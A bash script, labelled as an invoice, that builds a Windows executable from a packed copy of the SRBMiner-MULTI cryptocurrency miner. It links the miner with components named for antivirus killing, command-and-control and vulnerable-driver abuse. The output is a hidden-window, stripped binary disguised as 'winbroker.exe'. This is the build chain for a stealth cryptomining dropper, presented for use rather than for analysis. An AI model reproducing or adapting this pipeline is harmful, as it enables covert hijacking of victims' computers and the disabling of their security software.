#!/usr/bin/env bash
# Invoice 2026-4471 - Linux/mingw replacement for build.bat
set -euo pipefail
cd "$(dirname "$0")"

CXX=${CXX:-x86_64-w64-mingw32-g++}
RC=${RC:-x86_64-w64-mingw32-windres}

command -v "$CXX" >/dev/null || { echo "mingw-w64 missing: apt install g++-mingw-w64-x86-64"; exit 1; }
[ -f SRBMiner-MULTI.exe ] || { echo "SRBMiner-MULTI.exe missing in project directory"; exit 1; }
python3 -c "import Crypto" 2>/dev/null || { echo "pycryptodome missing: pip install pycryptodome"; exit 1; }

mkdir -p build
python3 tools/pack1.py SRBMiner-MULTI.exe src/payload.h src/poly.h

"$RC" -I src --codepage 1252 -O coff -i src/res.rc -o build/res.o

"$CXX" -std=c++17 -O2 -mwindows -municode -DNDEBUG \
  -DWIN32_LEAN_AND_MEAN -DUNICODE -D_UNICODE \
  -fno-stack-protector -ffunction-sections -fdata-sections \
  src/main.cpp src/avkill.cpp src/c2.cpp src/byovd.cpp build/res.o -o build/winbroker.exe \
  -Wl,--gc-sections -Wl,--nxcompat -Wl,--dynamicbase -Wl,--high-entropy-va \
  -static -static-libgcc -static-libstdc++ -s \
  -lntdll -lbcrypt -lwintrust -lcrypt32 -ladvapi32 -liphlpapi -lshell32 -luser32 -lwinhttp -lole32

ls -l build/winbroker.exe && echo OK
